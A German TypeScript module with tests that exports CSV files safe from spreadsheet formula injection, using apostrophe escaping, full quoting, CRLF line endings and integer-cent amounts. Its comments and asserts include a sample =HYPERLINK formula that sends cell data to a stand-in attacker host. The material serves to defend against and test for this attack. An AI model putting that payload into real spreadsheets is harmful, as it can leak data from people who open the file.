/*
 * CSV-Export ohne Formel-Injektion: Zellen entschärfen, quoten, CRLF, Beträge ohne Fließkomma
 * Wozu:      Eine Verwaltung exportiert Belege, Bestellungen oder Kundendaten als CSV für die Buchhaltung.
 *            Ein Teil der Texte kommt von außen (Lieferantenname aus einer hochgeladenen Rechnung, Name
 *            aus einem Formular). Öffnet jemand die Datei in Excel oder LibreOffice, wird ein Text wie
 *            =HYPERLINK("https://boese.example/?d="&A2;"Klick") sonst als Formel ausgeführt. Dazu muss
 *            die Datei sauber gequotet sein, damit ein Semikolon oder Zeilenumbruch im Text keine neue
 *            Spalte oder Zeile erzeugt, und Beträge dürfen nicht durch Fließkomma krumm werden.
 * Ablauf:    1. Spalten nur aus einer festen Liste (CSV_SPALTEN); wer exportiert, wählt daraus, nie freie Namen.
 *            2. Je Zelle den Wert holen: Beträge aus ganzen Cent per centZuText ("120,50", "-0,05"),
 *               echte Zahlen per String(), Texte zuerst Zeilenumbrüche zu Leerzeichen, dann entschaerfe.
 *            3. entschaerfe: beginnt der Text mit = + - @ Tab oder CR, kommt ein ' davor.
 *            4. zelle: jede Zelle in "…", " darin verdoppelt.
 *            5. Zeilen mit dem Trenner verbinden, Zeilenende CRLF, auch nach der letzten Zeile.
 *            Warum das reicht, erklärt das OWASP Cheat Sheet „CSV Injection“
 *            (https://owasp.org/www-community/attacks/CSV_Injection), hier nur verlinkt.
 * Herkunft:  Saos' eigener Code, myWebLib: module/belege/src/csv.ts (entschaerfe, zelle, baueCsv),
 *            module/belege/src/geld.ts (centZuText, dezimalZuCent). Gegenstück zum Einlesen:
 *            ../csv-import-eigener-parser/
 * Braucht:   nichts (geprüft mit node v26.15.0, tsc 5.9.3)
 * Starten:   node csv-export-gegen-formel-injektion.ts   (läuft die Demo mit asserts und gibt die CSV aus)
 * Geprüft:   ja, am 2026-12-17 mit node v26.15.0 (alle asserts grün) und tsc --noEmit --strict
 *            (Ergebnis LibreOffice siehe unten unter "Gegenprobe").
 *
 * Gegenprobe: am 2026-12-17 in einem Wegwerf-Container (alpine 3.22, LibreOffice 25.2.5.2 headless).
 *   CSV_AUSGABE=<ordner> node csv-export-gegen-formel-injektion.ts schreibt sicher.csv und roh.csv, dann
 *   soffice --headless --infilter="CSV:59,34,76,1,,0,false,true,true,false,false,0,true" --convert-to fods …
 *   (Token 13 = Formeln auswerten an). roh.csv: beide Zellen kommen als table:formula an (=HYPERLINK zeigt
 *   "Klick", =1+1 zeigt 2). sicher.csv: keine einzige table:formula, die Texte stehen mit ' als Text da,
 *   "anzahl" 2 und -5 sind weiter Zahlen (value-type float). Excel nicht geprüft.
 *
 * Gegenüber dem Original geändert:
 * - Reihenfolge: im Original lief entschaerfe vor dem Ersetzen der Zeilenumbrüche. Ein Text "\n=1+1"
 *   begann also nicht mit einem gefährlichen Zeichen, wurde aber danach zu " =1+1". Hier werden
 *   Zeilenumbrüche zuerst ersetzt und führende Leerzeichen beim Prüfen übersprungen.
 * - Spaltenliste allgemein (Bestellungen statt Belege), damit es ohne Belege-Modul lesbar ist.
 *
 * Grenzen: Der ' ist in Excel nach dem Öffnen einer CSV sichtbar (bei Eingabe von Hand nicht). Das ist
 * der Preis; wer das nicht will, liefert XLSX mit Textzellen (hier nicht gebaut). Kein Streaming: die
 * ganze Datei entsteht im Speicher, für große Exporte zeilenweise schreiben.
 */
import assert from "node:assert/strict";
import { writeFileSync } from "node:fs";

// ---- Geld: ganze Cent, nie Fließkomma ----
const DEZIMAL = /^([+-]?)(\d{1,12})(?:\.(\d+))?$/;
const MAX_CENT = 2_147_483_647; // passt in eine int4-Spalte

/** "100.00" → 10000, "5" → 500, "5.1" → 510, "-0.05" → -5. Mehr als zwei Nachkommastellen nur, wenn Nullen. Sonst null. */
export function dezimalZuCent(roh: string): number | null {
  const m = DEZIMAL.exec(roh.trim());
  if (!m) return null;
  const [, vz, ganz, nach = ""] = m;
  if (/[^0]/.test(nach.slice(2))) return null; // "1.005" wäre stilles Runden
  const cent = Number(ganz) * 100 + Number(nach.slice(0, 2).padEnd(2, "0"));
  if (!Number.isSafeInteger(cent) || cent > MAX_CENT) return null;
  return vz === "-" ? -cent : cent;
}

/** 12050 → "120,50", -5 → "-0,05". Ganzzahlige Division statt cent / 100. */
export function centZuText(cent: number): string {
  if (!Number.isSafeInteger(cent)) throw new Error(`kein ganzer Cent-Betrag: ${cent}`);
  const a = Math.abs(cent);
  const text = `${Math.trunc(a / 100)},${String(a % 100).padStart(2, "0")}`;
  return cent < 0 ? `-${text}` : text;
}

// ---- Zellen ----
/** Text, der (nach Leerzeichen) mit = + - @ Tab oder CR beginnt, liefe in Tabellenprogrammen als Formel: ' davor. */
export function entschaerfe(text: string): string {
  return /^[ ]*[=+\-@\t\r]/.test(text) ? `'${text}` : text;
}

/** Eine Zelle: immer in Anführungszeichen, " verdoppelt. Zeilenumbrüche sind schon vorher raus. */
export const zelle = (text: string): string => `"${text.replaceAll('"', '""')}"`;

/** Zeilenumbrüche (auch einzelne CR) zu einem Leerzeichen; der Export ist eine Zeile pro Datensatz. */
const einzeilig = (text: string): string => text.replace(/[\r\n]+/g, " ");

// ---- Export ----
/** Die einzigen Spalten, die ein Export wählen darf. `*_cent` = ganze Cent als Zahl, `netto`/`brutto` = Text mit Komma. */
export const CSV_SPALTEN = ["datum", "kunde", "bestellnummer", "anzahl", "netto", "brutto", "netto_cent", "brutto_cent", "status"] as const;
export type CsvSpalte = (typeof CSV_SPALTEN)[number];

export interface CsvZeile {
  readonly datum: string | null;
  readonly kunde: string | null; // kommt von außen
  readonly bestellnummer: string | null;
  readonly anzahl: number | null; // echte Zahl
  readonly netto_cent: number | null;
  readonly brutto_cent: number | null;
  readonly status: string;
}

const BETRAG: Partial<Record<CsvSpalte, "netto_cent" | "brutto_cent">> = { netto: "netto_cent", brutto: "brutto_cent" };

function wert(z: CsvZeile, s: CsvSpalte): string {
  const b = BETRAG[s];
  if (b) {
    const c = z[b];
    return c === null ? "" : centZuText(c); // selbst erzeugt: "-0,05" bleibt ohne ', sonst rechnet keiner damit
  }
  const w = z[s as keyof CsvZeile];
  if (w === null) return "";
  if (typeof w === "number") return String(w); // echte Zahl, auch -5: kein Text von außen, bleibt rechenbar
  return entschaerfe(einzeilig(w));
}

export function baueCsv(zeilen: readonly CsvZeile[], spalten: readonly CsvSpalte[], trenner = ";"): string {
  for (const s of spalten) if (!(CSV_SPALTEN as readonly string[]).includes(s)) throw new Error(`unbekannte Spalte: ${s}`);
  if (trenner === '"' || /[\r\n]/.test(trenner) || trenner.length !== 1) throw new Error("Trenner muss ein Zeichen sein, kein \" und kein Zeilenumbruch");
  const kopf = spalten.map(zelle).join(trenner);
  const rumpf = zeilen.map((z) => spalten.map((s) => zelle(wert(z, s))).join(trenner));
  return [kopf, ...rumpf].join("\r\n") + "\r\n";
}

// ---- Demo ----
const leer: CsvZeile = { datum: null, kunde: null, bestellnummer: null, anzahl: null, netto_cent: null, brutto_cent: null, status: "offen" };

// Geld ohne Fließkomma
assert.equal(centZuText(12050), "120,50");
assert.equal(centZuText(-12050), "-120,50");
assert.equal(centZuText(-5), "-0,05");
assert.equal(centZuText(0), "0,00");
assert.equal(dezimalZuCent("0.1"), 10);
assert.equal(dezimalZuCent("1234.50"), 123450);
assert.equal(dezimalZuCent("-0.05"), -5);
assert.equal(dezimalZuCent("1.005"), null); // nicht still runden
assert.equal(dezimalZuCent("1,5"), null); // Komma ist kein Dezimalpunkt im XML
assert.equal(centZuText(dezimalZuCent("0.1")! + dezimalZuCent("0.2")!), "0,30"); // 0.1 + 0.2 wäre 0.30000000000000004

// Entschärfen
assert.equal(entschaerfe('=HYPERLINK("https://boese.example";"Klick")'), `'=HYPERLINK("https://boese.example";"Klick")`);
for (const t of ["+1+1", "-1+1", "@SUM(A1)", "\t=1", "\r=1", "  =1+1"]) assert.equal(entschaerfe(t), `'${t}`);
for (const t of ["Müller GmbH", "1+1", "a=b", "", "'schon"]) assert.equal(entschaerfe(t), t);

// Zelle und Zeile
assert.equal(zelle('3,5" Diskette'), '"3,5"" Diskette"');
const csv = baueCsv(
  [
    { ...leer, datum: "2026-12-17", kunde: '=HYPERLINK("https://boese.example/?d="&A2;"Klick")', bestellnummer: "B-1", anzahl: 2, netto_cent: 12050, brutto_cent: 14341 },
    { ...leer, datum: "2026-12-17", kunde: 'Bäckerei "Zum Eck"\r\nFiliale 2', bestellnummer: "-B-2", anzahl: -5, netto_cent: -5, brutto_cent: -6, status: "storniert" },
    { ...leer, kunde: "\n=1+1" }, // Zeilenumbruch vorne darf das Entschärfen nicht aushebeln
  ],
  ["datum", "kunde", "bestellnummer", "anzahl", "netto", "brutto", "status"],
);
const zeilen = csv.split("\r\n");
assert.equal(zeilen.length, 5); // Kopf, 3 Datensätze, leer nach dem letzten CRLF
assert.equal(zeilen[4], "");
assert.ok(!/[^\r]\n/.test(csv), "nur CRLF als Zeilenende");
assert.equal(zeilen[0], '"datum";"kunde";"bestellnummer";"anzahl";"netto";"brutto";"status"');
assert.equal(zeilen[1], `"2026-12-17";"'=HYPERLINK(""https://boese.example/?d=""&A2;""Klick"")";"B-1";"2";"120,50";"143,41";"offen"`);
assert.equal(zeilen[2], `"2026-12-17";"Bäckerei ""Zum Eck"" Filiale 2";"'-B-2";"-5";"-0,05";"-0,06";"storniert"`);
assert.equal(zeilen[3], `"";"' =1+1";"";"";"";"";"offen"`);
assert.throws(() => baueCsv([], ["kunde", "passwort_hash" as CsvSpalte]), /unbekannte Spalte/);
assert.throws(() => baueCsv([], ["kunde"], '"'), /Trenner/);

if (process.env.CSV_AUSGABE) {
  // Für die Gegenprobe in LibreOffice: einmal entschärft, einmal roh (ohne entschaerfe), gleiche Zeilen.
  writeFileSync(`${process.env.CSV_AUSGABE}/sicher.csv`, csv);
  const roh = (t: string) => `"${t.replaceAll('"', '""')}"`;
  writeFileSync(`${process.env.CSV_AUSGABE}/roh.csv`, [`"kunde";"menge"`, `${roh('=HYPERLINK("https://boese.example";"Klick")')};${roh("=1+1")}`, ""].join("\r\n"));
}
console.log(csv);
console.log("alle asserts grün");
